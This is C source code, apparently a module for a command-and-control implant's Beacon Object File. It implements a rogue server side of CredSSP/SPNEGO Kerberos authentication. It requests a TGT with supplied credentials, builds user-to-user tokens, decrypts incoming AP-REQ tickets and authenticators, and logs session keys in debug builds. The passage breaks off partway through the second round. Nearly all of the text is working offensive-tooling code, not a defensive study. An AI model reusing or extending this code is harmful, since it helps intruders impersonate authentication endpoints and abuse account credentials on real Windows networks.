//dgb_server.c - server-side credssp/spnego handling for bof


#include "beacon.h"
#include "dgb_server.h"
#include "dgb_api.h"
#include "dgb_tssspasn1.h"
#include "dgb_spnegoasn1.h"
#include "dgb_krb5asn1.h"
#include "dgb_asn1_core.h"
#include "dgb_crypto.h"
#include "dgb_krb_flow.h"
#include "dgb_ntlm_extract.h"
#include "dgb_kerbtgs.h"


//log helpers

#ifdef DGB_PROD
//prod: hex dumps compile out entirely - no labels, no call overhead
#define DgbLogHex(label, data, len, maxBytes) do { } while (0)
#define DgbLogBuf(label, buf, maxBytes) do { } while (0)
#else
static void DgbLogHex(const char* label, const uint8_t* data, uint32_t len, uint32_t maxBytes)
{
    if (!data || len == 0) return;
    uint32_t n = (len > maxBytes) ? maxBytes : len;

    char buf[97]; // max 32 bytes * 3 chars
    for (uint32_t i = 0; i < n; i++) {
        buf[i*3] = "0123456789ABCDEF"[data[i] >> 4];
        buf[i*3+1] = "0123456789ABCDEF"[data[i] & 0xF];
        buf[i*3+2] = ' ';
    }
    buf[n*3 > 0 ? n*3-1 : 0] = '\0';

    DGB_DBG("[DGB] %s[%u]: %s", label, len, buf);
}

static void DgbLogBuf(const char* label, const DGB_BUFFER* buf, uint32_t maxBytes)
{
    if (!buf || !buf->data || buf->length == 0) return;
    DgbLogHex(label, buf->data, buf->length, maxBytes);
}
#endif


//string helpers

static void wcopy(wchar_t* dst, const wchar_t* src, uint32_t cap)
{
    if (!dst || !cap) return;
    if (!src) { dst[0] = 0; return; }
    uint32_t i;
    for (i = 0; i < cap - 1 && src[i]; i++)
        dst[i] = src[i];
    dst[i] = 0;
}


//server initialization

void DgbServerInit(
    DGB_SERVER_CTX* ctx,
    const wchar_t* realm,
    const wchar_t* user,
    const wchar_t* pass)
{
    MSVCRT$memset(ctx, 0, sizeof(*ctx));
    wcopy(ctx->realm, realm, 128);
    wcopy(ctx->user, user, 128);
    wcopy(ctx->pass, pass, 256);
    ctx->currentRound = 0;

    //random initial sequence number per run (31-bit, nonzero).
    //load-bearing relationship: round 2 sends it as the AP-REP sequence number
    //and uses it for the mechlist MIC; round 3 starts GSS wrap at seqNum + 1
    uint32_t seq = 0;
    if (!DgbGenRandom((uint8_t*)&seq, sizeof(seq))) seq = 0x12345678;
    seq &= 0x7FFFFFFF;
    if (!seq) seq = 0x12345678;
    ctx->seqNum = seq;
}

void DgbServerFree(DGB_SERVER_CTX* ctx)
{
    if (!ctx) return;
    DgbBufFree(&ctx->mechlistDer);
    MSVCRT$memset(ctx, 0, sizeof(*ctx));
}


//extract mechtoken/responsetoken from spnego negtokeninit or negtokentarg

BOOL DgbSpnegoExtractResponseToken(
    const DGB_BUFFER* spnego,
    DGB_BUFFER* tokenOut)
{
    DgbBufClear(tokenOut);
    if (!spnego || !spnego->data || !spnego->length) return FALSE;

    DGB_DBG("[DGB] extract-token: len=%d first=0x%02X",
        spnego->length, spnego->data[0]);

    //first check if it's wrapped in GSS InitialContextToken (0x60 tag)
    if (spnego->data[0] == 0x60) {
        DGB_DBG("[DGB] extract-token: trying InitialNegToken decoder");
        InitialNegToken* init = NULL;
        BOOL decRet = DgbSpnegoDecodeInitialNegToken(spnego->data, spnego->length, &init);
        DGB_DBG("[DGB] extract-token: InitialNegToken dec=%d init=%p", decRet, (void*)init);
        if (decRet && init) {
            NegotiationToken* nt = &init->negToken;
            DGB_DBG("[DGB] extract-token: InitialNegToken choice=%d bitmask=0x%X",
                nt->choice, nt->u.negTokenInit.bit_mask);
            if (nt->choice == negTokenInit_chosen) {
                if ((nt->u.negTokenInit.bit_mask & NegTokenInit_mechToken_present) &&
                    nt->u.negTokenInit.mechToken.value &&
                    nt->u.negTokenInit.mechToken.length > 0)
                {
                    DGB_DBG("[DGB] extract-token: InitialNegToken->negTokenInit mechToken len=%d",
                        nt->u.negTokenInit.mechToken.length);
                    DgbBufInit(tokenOut, nt->u.negTokenInit.mechToken.length);
                    DgbBufAppend(tokenOut, nt->u.negTokenInit.mechToken.value,
                                nt->u.negTokenInit.mechToken.length);
                }
            }
            DgbSpnegoFreeInitialNegToken(init);
            return tokenOut->length > 0;
        }
    }

    //decode NegotiationToken (A0 = NegTokenInit, A1 = NegTokenTarg)
    NegotiationToken* nt = NULL;
    if (!DgbSpnegoDecodeNegotiationToken(spnego->data, spnego->length, &nt) || !nt) {
        DGB_DBG("[DGB] extract-token: DgbSpnegoDecodeNegotiationToken unsuccessful");
        return FALSE;
    }

    DGB_DBG("[DGB] extract-token: choice=%d", nt->choice);

    if (nt->choice == negTokenInit_chosen) {
        if ((nt->u.negTokenInit.bit_mask & NegTokenInit_mechToken_present) &&
            nt->u.negTokenInit.mechToken.value &&
            nt->u.negTokenInit.mechToken.length > 0)
        {
            DGB_DBG("[DGB] extract-token: negTokenInit mechToken len=%d",
                nt->u.negTokenInit.mechToken.length);
            DgbBufInit(tokenOut, nt->u.negTokenInit.mechToken.length);
            DgbBufAppend(tokenOut, nt->u.negTokenInit.mechToken.value,
                        nt->u.negTokenInit.mechToken.length);
        }
    }
    else if (nt->choice == negTokenTarg_chosen) {
        DGB_DBG("[DGB] extract-token: negTokenTarg bitmask=0x%X respTok.val=%p respTok.len=%d",
            nt->u.negTokenTarg.bit_mask,
            (void*)nt->u.negTokenTarg.responseToken.value,
            nt->u.negTokenTarg.responseToken.length);
        if ((nt->u.negTokenTarg.bit_mask & responseToken_present) &&
            nt->u.negTokenTarg.responseToken.value &&
            nt->u.negTokenTarg.responseToken.length > 0)
        {
            DGB_DBG("[DGB] extract-token: negTokenTarg responseToken len=%d",
                nt->u.negTokenTarg.responseToken.length);
            DgbBufInit(tokenOut, nt->u.negTokenTarg.responseToken.length);
            DgbBufAppend(tokenOut, nt->u.negTokenTarg.responseToken.value,
                        nt->u.negTokenTarg.responseToken.length);
        }
    }

    DgbSpnegoFreeNegotiationToken(nt);
    return tokenOut->length > 0;
}


//unwrap gss initialcontexttoken to get inner kerberos message

BOOL DgbGssUnwrap(
    const DGB_BUFFER* gssToken,
    uint16_t* tokIdOut,
    DGB_BUFFER* krbMsgOut)
{
    DgbBufClear(krbMsgOut);
    if (tokIdOut) *tokIdOut = 0;
    if (!gssToken || !gssToken->data || !gssToken->length) return FALSE;

    const uint8_t* payload = NULL;
    uint32_t payloadLen = 0;
    if (!DgbGssSkipOid(gssToken->data, gssToken->length, &payload, &payloadLen)) {
        return FALSE;
    }

    if (payloadLen < 2) return FALSE;
    if (tokIdOut) {
        *tokIdOut = (uint16_t)((payload[0] << 8) | payload[1]);
    }

    uint32_t krbLen = payloadLen - 2;
    if (krbLen > 0) {
        DgbBufInit(krbMsgOut, krbLen);
        DgbBufAppend(krbMsgOut, payload + 2, krbLen);
    }

    return krbMsgOut->length > 0;
}


//extract spnego from tsrequest

BOOL DgbServerExtractSpnego(
    const DGB_BUFFER* tsRequest,
    DGB_BUFFER* spnegoOut)
{
    DgbBufClear(spnegoOut);
    if (!tsRequest || !tsRequest->data || !tsRequest->length) {
        DGB_ERR( "[DGB] extract-spnego: null input");
        return FALSE;
    }

    DGB_DBG("[DGB] extract-spnego: len=%d first=0x%02X",
        tsRequest->length, tsRequest->data[0]);

    uint8_t first = tsRequest->data[0];
    if (first == 0x60 || (first & 0xE0) == 0xA0) {
        DGB_DBG("[DGB] extract-spnego: direct SPNEGO");
        DgbBufInit(spnegoOut, tsRequest->length);
        DgbBufAppend(spnegoOut, tsRequest->data, tsRequest->length);
        return TRUE;
    }

    DGB_DBG("[DGB] extract-spnego: decoding TSRequest");
    TSRequest* ts = NULL;
    if (!DgbTsDecodeRequest(tsRequest->data, tsRequest->length, &ts) || !ts) {
        DGB_ERR( "[DGB] extract-spnego: DgbTsDecodeRequest unsuccessful");
        return FALSE;
    }

    DGB_DBG("[DGB] extract-spnego: TSReq flags=0x%X ver=%d NegoTokens=%p",
        ts->Flags, ts->Version, (void*)ts->NegoTokens);

    if ((ts->Flags & TSREQUEST_HAS_NEGOTOKENS) && ts->NegoTokens) {
        ASN1octetstring_t* tok = &ts->NegoTokens->NegoToken;
        DGB_DBG("[DGB] extract-spnego: NegoToken len=%d", tok->length);
        if (tok->value && tok->length > 0) {
            DgbBufInit(spnegoOut, tok->length);
            DgbBufAppend(spnegoOut, tok->value, tok->length);
            DgbTsFreeRequest(ts);
            return TRUE;
        }
    } else {
        DGB_ERR( "[DGB] extract-spnego: no NegoTokens");
    }

    DgbTsFreeRequest(ts);
    return FALSE;
}


//build tsrequest with negotokens

BOOL DgbServerBuildTsRequestWithNego(
    const DGB_BUFFER* spnego,
    DGB_BUFFER* tsRequestOut)
{
    DgbBufClear(tsRequestOut);
    if (!spnego || !spnego->data || !spnego->length) return FALSE;

    NegoData nd;
    MSVCRT$memset(&nd, 0, sizeof(nd));
    nd.NegoToken.value = spnego->data;
    nd.NegoToken.length = spnego->length;

    TSRequest ts;
    MSVCRT$memset(&ts, 0, sizeof(ts));
    ts.Version = 6;
    ts.Flags = TSREQUEST_HAS_NEGOTOKENS;
    ts.NegoTokens = &nd;

    return DgbTsEncodeRequest(&ts, tsRequestOut);
}


//build tsrequest with pubkeyauth only

BOOL DgbServerBuildTsRequestWithPubKey(
    const DGB_BUFFER* pubKeyAuth,
    DGB_BUFFER* tsRequestOut)
{
    DgbBufClear(tsRequestOut);
    if (!pubKeyAuth || !pubKeyAuth->data || !pubKeyAuth->length) return FALSE;

    TSRequest ts;
    MSVCRT$memset(&ts, 0, sizeof(ts));
    ts.Version = 6;
    ts.Flags = TSREQUEST_HAS_PUBKEYAUTH;
    ts.PubKeyAuth.value = pubKeyAuth->data;
    ts.PubKeyAuth.length = pubKeyAuth->length;

    return DgbTsEncodeRequest(&ts, tsRequestOut);
}


//wrap in gss initialcontexttoken

BOOL DgbServerWrapGssIct(
    const DGB_BUFFER* krbMsg,
    uint16_t tokId,
    BOOL useU2uOid,
    DGB_BUFFER* gssOut)
{
    DgbBufClear(gssOut);
    if (!krbMsg || !krbMsg->data || !krbMsg->length) return FALSE;

    const uint8_t* oid;
    uint32_t oidLen;
    if (useU2uOid) {
        oid = DGB_OID_KERBEROS_U2U;
        oidLen = DGB_OID_KERBEROS_U2U_LEN;
    } else {
        oid = DGB_OID_KERBEROS;
        oidLen = DGB_OID_KERBEROS_LEN;
    }

    DGB_BUFFER payload = {0};
    if (!DgbBufInit(&payload, 2 + krbMsg->length)) return FALSE;

    uint8_t tidBE[2] = { (uint8_t)(tokId >> 8), (uint8_t)(tokId & 0xFF) };
    DgbBufAppend(&payload, tidBE, 2);
    DgbBufAppend(&payload, krbMsg->data, krbMsg->length);

    if (!DgbBufInit(gssOut, 32 + oidLen + payload.length)) {
        DgbBufFree(&payload);
        return FALSE;
    }

    BOOL ok = DgbGssWrap(gssOut, oid, oidLen, payload.data, payload.length);
    DgbBufFree(&payload);
    return ok;
}


//build spnego negtokenresp

BOOL DgbServerBuildNegTokenResp(
    int negResult,
    const DGB_BUFFER* responseToken,
    const DGB_BUFFER* mechListMic,
    BOOL includeSupportedMech,
    DGB_BUFFER* spnegoOut)
{
    DgbBufClear(spnegoOut);

    SPNEGO_NEGSTATE negState;
    if (negResult == 0) negState = SPNEGO_accept_completed;
    else if (negResult == 1) negState = SPNEGO_accept_incomplete;
    else negState = SPNEGO_reject;

    const uint8_t* mechOid = NULL;
    uint32_t mechOidLen = 0;
    if (includeSupportedMech) {
        mechOid = DGB_OID_MS_KERBEROS;
        mechOidLen = DGB_OID_MS_KERBEROS_LEN;
    }

    return DgbSpnegoBuildResp(
        spnegoOut,
        negState,
        mechOid, mechOidLen,
        responseToken ? responseToken->data : NULL,
        responseToken ? responseToken->length : 0,
        mechListMic ? mechListMic->data : NULL,
        mechListMic ? mechListMic->length : 0);
}


//read der length at offset, return header size
static BOOL read_der_len(const uint8_t* buf, uint32_t bufLen, uint32_t off,
                         uint32_t* pLen, uint32_t* pHdrLen)
{
    if (off >= bufLen) return FALSE;
    uint8_t b = buf[off];
    if ((b & 0x80) == 0) {
        *pLen = b;
        *pHdrLen = 1;
        return (off + 1 + *pLen <= bufLen);
    }
    uint32_t n = b & 0x7F;
    if (n == 0 || n > 4 || off + 1 + n > bufLen) return FALSE;
    *pLen = 0;
    uint32_t i;
    for (i = 0; i < n; ++i) {
        *pLen = (*pLen << 8) | buf[off + 1 + i];
    }
    *pHdrLen = 1 + n;
    return (off + *pHdrLen + *pLen <= bufLen);
}

BOOL DgbServerExtractMechlist(
    const DGB_BUFFER* spnego,
    DGB_BUFFER* mechlistOut)
{
    DgbBufClear(mechlistOut);
    if (!spnego || !spnego->data || spnego->length < 4) {
        DGB_DBG("[DGB] extract-mechlist: too short len=%d", spnego ? spnego->length : 0);
        return FALSE;
    }

    const uint8_t* p = spnego->data;
    uint32_t len = spnego->length;
    uint32_t vLen, hLen;

    DGB_DBG("[DGB] extract-mechlist: first=0x%02X len=%d", p[0], len);

    if (p[0] == 0x60) {
        if (!read_der_len(p, len, 1, &vLen, &hLen)) return FALSE;
        uint32_t off = 1 + hLen;
        if (off >= len) return FALSE;

        if (p[off] != 0x06) return FALSE;
        if (!read_der_len(p, len, off + 1, &vLen, &hLen)) return FALSE;
        off += 1 + hLen + vLen;
        if (off >= len) return FALSE;

        p += off;
        len -= off;
    }

    if (len < 2 || p[0] != 0xA0) {
        DGB_DBG("[DGB] extract-mechlist: not NegTokenInit, first=0x%02X", p[0]);
        return FALSE;
    }

    if (!read_der_len(p, len, 1, &vLen, &hLen)) return FALSE;
    uint32_t ntOff = 1 + hLen;
    if (ntOff + vLen > len) return FALSE;

    p += ntOff;
    len = vLen;
    if (len < 2 || p[0] != 0x30) return FALSE;

    if (!read_der_len(p, len, 1, &vLen, &hLen)) return FALSE;
    uint32_t seqOff = 1 + hLen;
    if (seqOff + vLen > len) return FALSE;

    const uint8_t* content = p + seqOff;
    uint32_t contentLen = vLen;

    if (contentLen < 2 || content[0] != 0xA0) return FALSE;

    if (!read_der_len(content, contentLen, 1, &vLen, &hLen)) return FALSE;
    uint32_t mtOff = 1 + hLen;
    if (mtOff + vLen > contentLen) return FALSE;

    DgbBufInit(mechlistOut, vLen);
    DgbBufAppend(mechlistOut, content + mtOff, vLen);

    DGB_DBG("[DGB] extract-mechlist: len=%d", mechlistOut->length);
    return mechlistOut->length > 0;
}


//build tgt-reply

BOOL DgbServerBuildTgtReply(
    DGB_SERVER_CTX* ctx,
    const DGB_BUFFER* asrepDer,
    const DGB_BUFFER* ticketDer,
    DGB_BUFFER* tgtReplyOut)
{
    (void)ctx;
    (void)asrepDer;
    DgbBufClear(tgtReplyOut);
    if (!ticketDer || !ticketDer->data || !ticketDer->length) return FALSE;

    DGB_BUFFER content = {0};
    if (!DgbBufInit(&content, 16 + ticketDer->length)) return FALSE;

    uint8_t pvno[] = { 0xA0, 0x03, 0x02, 0x01, 0x05 };
    DgbBufAppend(&content, pvno, 5);

    uint8_t msgType[] = { 0xA1, 0x03, 0x02, 0x01, 0x11 };
    DgbBufAppend(&content, msgType, 5);

    DgbBufAppendByte(&content, 0xA2);
    DgbBufAppendDerLen(&content, ticketDer->length);
    DgbBufAppend(&content, ticketDer->data, ticketDer->length);

    if (!DgbBufInit(tgtReplyOut, 8 + content.length)) {
        DgbBufFree(&content);
        return FALSE;
    }
    DgbBufAppendByte(tgtReplyOut, 0x30);
    DgbBufAppendDerLen(tgtReplyOut, content.length);
    DgbBufAppend(tgtReplyOut, content.data, content.length);

    DgbBufFree(&content);

    DGB_DBG("[DGB] TGT-REPLY built, len=%d", tgtReplyOut->length);
    DgbLogBuf("tgt-reply", tgtReplyOut, 16);
    return TRUE;
}


//compute mic

BOOL DgbServerComputeMic(
    DGB_SERVER_CTX* ctx,
    const DGB_BUFFER* mechlist,
    DGB_BUFFER* micOut)
{
    DGB_DBG("[DGB] compute-mic: begin");
    DgbBufClear(micOut);
    if (!mechlist || !mechlist->data || !mechlist->length) {
        DGB_ERR( "[DGB] compute-mic: bad mechlist");
        return FALSE;
    }

    DGB_DBG("[DGB] compute-mic: etype=%d keyLen=%d mechlistLen=%d",
        ctx->acceptorEtype, ctx->acceptorSubkeyLen, mechlist->length);

    BOOL ret = DgbSpnegoMakeMic(
        ctx->acceptorEtype,
        ctx->acceptorSubkey, ctx->acceptorSubkeyLen,
        ctx->seqNum,
        mechlist->data, mechlist->length,
        micOut);

    DGB_DBG("[DGB] compute-mic: DgbSpnegoMakeMic returned %d", ret);
    return ret;
}


//round 1 tgt-request -> tgt-reply

BOOL DgbServerRound1(
    DGB_SERVER_CTX* ctx,
    const DGB_BUFFER* input,
    DGB_BUFFER* output)
{
    DGB_DBG("[DGB] round 1: input len=%d", input ? input->length : 0);

    DgbBufClear(output);
    ctx->currentRound = 1;

    DGB_BUFFER spnego = {0};
    DgbServerExtractSpnego(input, &spnego);
    if (spnego.length > 0) {
        DGB_DBG("[DGB] round 1: spnego len=%d", spnego.length);
        DgbLogBuf("r1-spnego", &spnego, 16);
        DgbServerExtractMechlist(&spnego, &ctx->mechlistDer);
        if (ctx->mechlistDer.length > 0) {
            DGB_DBG("[DGB] round 1: extracted mechlist len=%d", ctx->mechlistDer.length);
            DgbLogBuf("r1-mechlist", &ctx->mechlistDer, 16);
        }
    } else {
        DGB_DBG("[DGB] round 1: no SPNEGO (TSSSP initial request)");
    }

    DGB_DBG("[DGB] round 1: calling DgbKrbProbeAsReq");
    AS_REQ_RESULT asReqResult = {0};
    if (!DgbKrbProbeAsReq(ctx->realm, ctx->user, ctx->pass,
        g_dgbKdcOverride[0] ? g_dgbKdcOverride : NULL, TRUE, &asReqResult)) {
        DGB_ERR( "[DGB] round 1: DgbKrbProbeAsReq unsuccessful");
        DgbBufFree(&spnego);
        return FALSE;
    }
    DGB_DBG("[DGB] round 1: asReqResult.kind=%d rawRepDer.len=%d",
        asReqResult.kind, asReqResult.rawRepDer.length);

    if (asReqResult.kind != ASREQ_SUCCESS || asReqResult.rawRepDer.length == 0) {
        DGB_ERR( "[DGB] round 1: AS-REQ not successful");
        DgbKrbFreeAsReqResult(&asReqResult);
        DgbBufFree(&spnego);
        return FALSE;
    }

    AS_REP_OUTPUT asRepOut = {0};
    if (!DgbKrbProcessAsRep(&asReqResult.rawRepDer, ctx->pass, asReqResult.saltUsed, &asRepOut)) {
        //decrypt with the wrong salt/password lands here (plaintext); key
        //mode: the checksum verify unsuccessful = wrong key material
        if (g_dgbKeyMode != DGB_KEYMODE_NONE) {
            DGB_ERR(
                "[DGB] round 1: AS-REP decryption rejected at checksum verification - "
                "the supplied key does not belong to this account");
        } else {
            DGB_ERR(
                "[DGB] round 1: could not process the AS-REP (decryption with salt '%ls' - incorrect password or salt)",
                asReqResult.saltUsed);
        }
        DgbKrbFreeAsReqResult(&asReqResult);
        DgbBufFree(&spnego);
        return FALSE;
    }

    ctx->sessionEtype = asRepOut.sessionEtype;
    ctx->sessionKeyLen = (asRepOut.sessionKey.length < 32) ? asRepOut.sessionKey.length : 32;
    MSVCRT$memcpy(ctx->sessionKey, asRepOut.sessionKey.data, ctx->sessionKeyLen);
    DGB_DBG("[DGB] round 1: stored session key etype=%d len=%d",
        ctx->sessionEtype, ctx->sessionKeyLen);
    DgbLogHex("r1-session-key", ctx->sessionKey, ctx->sessionKeyLen, 8);

    DGB_DBG("[DGB] round 1: ticketDer.len=%d", asRepOut.ticketDer.length);
    DGB_BUFFER tgtReply = {0};
    if (!DgbServerBuildTgtReply(ctx, &asReqResult.rawRepDer, &asRepOut.ticketDer, &tgtReply)) {
        DGB_ERR( "[DGB] round 1: TGT-REPLY build unsuccessful");
        DgbKrbFreeAsRepOutput(&asRepOut);
        DgbKrbFreeAsReqResult(&asReqResult);
        DgbBufFree(&spnego);
        return FALSE;
    }

    DGB_BUFFER gssIct = {0};
    if (!DgbServerWrapGssIct(&tgtReply, 0x0401, TRUE, &gssIct)) {
        DGB_ERR( "[DGB] round 1: GSS wrap unsuccessful");
        DgbBufFree(&tgtReply);
        DgbKrbFreeAsRepOutput(&asRepOut);
        DgbKrbFreeAsReqResult(&asReqResult);
        DgbBufFree(&spnego);
        return FALSE;
    }
    DGB_DBG("[DGB] round 1: gssIct.len=%d", gssIct.length);
    DgbLogBuf("gss-ict", &gssIct, 16);

    DGB_BUFFER negTokenResp = {0};
    if (!DgbServerBuildNegTokenResp(1, &gssIct, NULL, TRUE, &negTokenResp)) {
        DGB_ERR( "[DGB] round 1: NegTokenResp build unsuccessful");
        DgbBufFree(&gssIct);
        DgbBufFree(&tgtReply);
        DgbKrbFreeAsRepOutput(&asRepOut);
        DgbKrbFreeAsReqResult(&asReqResult);
        DgbBufFree(&spnego);
        return FALSE;
    }
    DGB_DBG("[DGB] round 1: negTokenResp.len=%d", negTokenResp.length);
    DgbLogBuf("neg-token-resp", &negTokenResp, 16);

    if (!DgbServerBuildTsRequestWithNego(&negTokenResp, output)) {
        DGB_ERR( "[DGB] round 1: TSRequest build unsuccessful");
    }
    DGB_DBG("[DGB] round 1: output.len=%d", output->length);
    DgbLogBuf("r1-output", output, 16);

    DgbBufFree(&negTokenResp);
    DgbBufFree(&gssIct);
    DgbBufFree(&tgtReply);
    DgbKrbFreeAsRepOutput(&asRepOut);
    DgbKrbFreeAsReqResult(&asReqResult);
    DgbBufFree(&spnego);

    return output->length > 0;
}


//round 2: ap-req -> ap-rep

BOOL DgbServerRound2(
    DGB_SERVER_CTX* ctx,
    const DGB_BUFFER* input,
    DGB_BUFFER* output)
{
    DgbBufClear(output);
    ctx->currentRound = 2;

    DGB_DBG("[DGB] round 2: input len=%d", input ? input->length : 0);

    //1 extract SPNEGO from TSRequest
    DGB_BUFFER spnego = {0};
    if (!DgbServerExtractSpnego(input, &spnego) || spnego.length == 0) {
        DGB_ERR( "[DGB] round 2: no SPNEGO in input");
        return FALSE;
    }
    DGB_DBG("[DGB] round 2: spnego len=%d", spnego.length);

    //1b extract mechlist if not done in R1
    if (ctx->mechlistDer.length == 0) {
        DGB_DBG("[DGB] round 2: mechlist not extracted in R1, trying R2 extraction");
        DgbServerExtractMechlist(&spnego, &ctx->mechlistDer);
        DGB_DBG("[DGB] round 2: extracted mechlist len=%d", ctx->mechlistDer.length);
    } else {
        DGB_DBG("[DGB] round 2: using mechlist from R1, len=%d", ctx->mechlistDer.length);
    }

    //2 parse SPNEGO to get responseToken
    DGB_BUFFER gssToken = {0};
    if (!DgbSpnegoExtractResponseToken(&spnego, &gssToken) || gssToken.length == 0) {
        DGB_ERR( "[DGB] round 2: no responseToken in SPNEGO");
        DgbBufFree(&spnego);
        return FALSE;
    }
    DgbBufFree(&spnego);
    DGB_DBG("[DGB] round 2: gssToken len=%d", gssToken.length);

    //3 strip GSS wrapper
    DGB_BUFFER apReqDer = {0};
    uint16_t tokId = 0;
    if (!DgbGssUnwrap(&gssToken, &tokId, &apReqDer) || apReqDer.length == 0) {
        DGB_ERR( "[DGB] round 2: could not unwrap GSS token");
        DgbBufFree(&gssToken);
        return FALSE;
    }
    DgbBufFree(&gssToken);
    DGB_DBG("[DGB] round 2: AP-REQ len=%d tokId=0x%04X", apReqDer.length, tokId);

    //4 decode AP-REQ
    KERB_AP_REQUEST* apReq = NULL;
    if (!DgbKrbDecodeApRequest(apReqDer.data, apReqDer.length, &apReq) || !apReq) {
        DGB_ERR( "[DGB] round 2: could not decode AP-REQ");
        DgbBufFree(&apReqDer);
        return FALSE;
    }
    DGB_DBG("[DGB] round 2: AP-REQ decoded, ticket etype=%d",
        apReq->ticket.encrypted_part.encryption_type);

    //5 decrypt ticket using session key from round 1
    DGB_BUFFER ticketCipher = {0};
    DgbBufInit(&ticketCipher, apReq->ticket.encrypted_part.cipher_text.length);
    DgbBufAppend(&ticketCipher, apReq->ticket.encrypted_part.cipher_text.value,
                apReq->ticket.encrypted_part.cipher_text.length);

    DGB_BUFFER sessionKeyBuf = {0};
    DgbBufInit(&sessionKeyBuf, ctx->sessionKeyLen);
    DgbBufAppend(&sessionKeyBuf, ctx->sessionKey, ctx->sessionKeyLen);

    DGB_DBG("[DGB] round 2: decrypting ticket etype=%d keyLen=%d cipherLen=%d",
        ctx->sessionEtype, ctx->sessionKeyLen, ticketCipher.length);
    DgbLogHex("r2-session-key", ctx->sessionKey, ctx->sessionKeyLen, 8);

    DGB_BUFFER ticketPlain = {0};
    if (!DgbKrbDecrypt(ctx->sessionEtype, KU_AsRepTgsRep, &sessionKeyBuf, &ticketCipher, &ticketPlain)) {
        DGB_ERR( "[DGB] round 2: could not decrypt ticket");
        DgbBufFree(&ticketCipher);
        DgbBufFree(&sessionKeyBuf);
        DgbBufFree(&apReqDer);
        DgbKrbFreeApRequest(apReq);
        return FALSE;
    }
    DgbBufFree(&ticketCipher);
    DGB_DBG("[DGB] round 2: ticket decrypted, len=%d", ticketPlain.length);
    DgbLogBuf("ticket-plain", &ticketPlain, 8);

    //6 decode decrypted ticket
    KERB_ENCRYPTED_TICKET* encTkt = NULL;
    if (!DgbKrbDecodeEncryptedTicket(ticketPlain.data, ticketPlain.length, &encTkt) || !encTkt) {
        DGB_ERR( "[DGB] round 2: could not decode ticket");
        DgbBufFree(&ticketPlain);
        DgbBufFree(&sessionKeyBuf);
        DgbBufFree(&apReqDer);
        DgbKrbFreeApRequest(apReq);
        return FALSE;
    }
    DgbBufFree(&ticketPlain);

    int tktKeyEtype = encTkt->key.keytype;
    uint32_t tktKeyLen = encTkt->key.keyvalue.length;
    uint8_t tktKey[32];
    if (tktKeyLen > 32) tktKeyLen = 32;
    MSVCRT$memcpy(tktKey, encTkt->key.keyvalue.value, tktKeyLen);
    DGB_DBG("[DGB] round 2: ticket session key etype=%d len=%d", tktKeyEtype, tktKeyLen);
    DgbLogHex("ticket-key", tktKey, tktKeyLen, 8);
    DgbKrbFreeEncryptedTicket(encTkt);

    //7 decrypt authenticator
    DGB_BUFFER authCipher = {0};
    DgbBufInit(&authCipher, apReq->authenticator.cipher_text.length);
    DgbBufAppend(&authCipher, apReq->authenticator.cipher_text.value,
                apReq->authenticator.cipher_text.length);

    int authEtype = apReq->authenticator.encryption_type;
    DgbBufFree(&apReqDer);
    DGB_DBG("[DGB] round 2: authCipher len=%d authEtype=%d tktKeyEtype=%d",
        authCipher.length, authEtype, tktKeyEtype);
    DgbLogBuf("auth-cipher", &authCipher, 8);

    if (authEtype != tktKeyEtype) {
        DGB_DBG("[DGB] round 2: NOTE etype mismatch auth=%d tkt=%d - the authenticator etype wins",
            authEtype, tktKeyEtype);
    }

    DGB_BUFFER tktKeyBuf = {0};
    DgbBufInit(&tktKeyBuf, tktKeyLen);
    DgbBufAppend(&tktKeyBuf, tktKey, tktKeyLen);

    DGB_DBG("[DGB] round 2: decrypting auth with tktKey etype=%d len=%d ku=%d",
        authEtype, tktKeyLen, KU_ApReqAuthenticator);

    DGB_BUFFER authPlain = {0};
    if (!DgbKrbDecrypt(authEtype, KU_ApReqAuthenticator, &tktKeyBuf, &authCipher, &authPlain)) {
        DGB_ERR( "[DGB] round 2: could not decrypt authenticator (etype=%d cipherLen=%d)",
            tktKeyEtype, authCipher.length);
        DgbBufFree(&authCipher);
        DgbBufFree(&tktKeyBuf);
        DgbBufFree(&sessionKeyBuf);
        DgbKrbFreeApRequest(apReq);
        return FALSE;
    }
    DgbBufFree(&authCipher);
    DgbKrbFreeApRequest(apReq);
    DGB_DBG("[DGB] round 2: authenticator decrypted, len=%d", authPlain.length);

    //8 decode authenticator
    KERB_AUTHENTICATOR* auth = NULL;
    if (!DgbKrbDecodeAuthenticator(authPlain.data, authPlain.length, &auth) || !auth) {
        DGB_ERR( "[DGB] round 2: could not decode authenticator");
        DgbBufFree(&authPlain);
        DgbBufFree(&tktKeyBuf);
        DgbBufFree(&sessionKeyBuf);
        return FALSE;
    }
    DgbBufFree(&authPlain);

    int initKeyEtype = tktKeyEtype;
    uint8_t initKey[32];
    uint32_t initKeyLen = tktKeyLen;
    MSVCRT$memcpy(initKey, tktKey, tktKeyLen);

    if (auth->bit_mask & KERB_AUTHENTICATOR_subkey_present) {
        initKeyEtype = auth->subkey.keytype;
        initKeyLen = auth->subkey.keyvalue.length;
        if (initKeyLen > 32) initKeyLen = 32;
        MSVCRT$memcpy(initKey, auth->subkey.keyvalue.value, initKeyLen);
        DGB_DBG("[DGB] round 2: initiator subkey etype=%d len=%d", initKeyEtype, initKeyLen);
    } else {
        DGB_DBG("[DGB] round 2: no initiator subkey, using ticket key");
    }

    KERB_TIME ctime;
    MSVCRT$memcpy(&ctime, &auth->client_time, sizeof(KERB_TIME));
    int32_t cusec = auth->client_usec;

    uint32_t initSeq = 0;
    if (auth->bit_mask & KERB_AUTHENTICATOR_sequence_number_present) {
        uint32_t slen = auth->sequence_number.length;
        const uint8_t* sval = auth->sequence_number.value;
        if (sval && slen > 0 && slen <= 4) {
            for (uint32_t i = 0; i < slen; ++i) {
                initSeq = (initSeq << 8) | sval[i];
            }
        }
    }
    DGB_DBG("[DGB] round 2: initiator seq=%u", initSeq);
    DgbKrbFreeAuthenticator(auth);
    DgbBufFree(&tktKeyBuf);
    DgbBufFree(&sessionKeyBuf);

    //9 set up acceptor subkey (random per run). when the session key is RC4
    //(legacy RC4-only account), force an AES256 acceptor subkey instead: the acceptor
    //chooses the GSS seal key (acceptor subkey > initiator subkey > session
    //key precedence), and our seal/MIC path is AES-shaped - the client honors
    //the subkey regardless of the session etype
    ctx->acceptorEtype = (initKeyEtype == 17 || initKeyEtype == 18) ? initKeyEtype : 18;
    ctx->acceptorSubkeyLen = (ctx->acceptorEtype == 18) ? 32 : 16;
    if (!DgbGenRandom(ctx->acceptorSubkey, ctx->acceptorSubkeyLen)) {
        //never emit constant key material: an RNG failure fails the round
        DGB_ERR( "[DGB] round 2: could not generate the acceptor subkey (BCryptGenRandom)");
        return FALSE;
    }

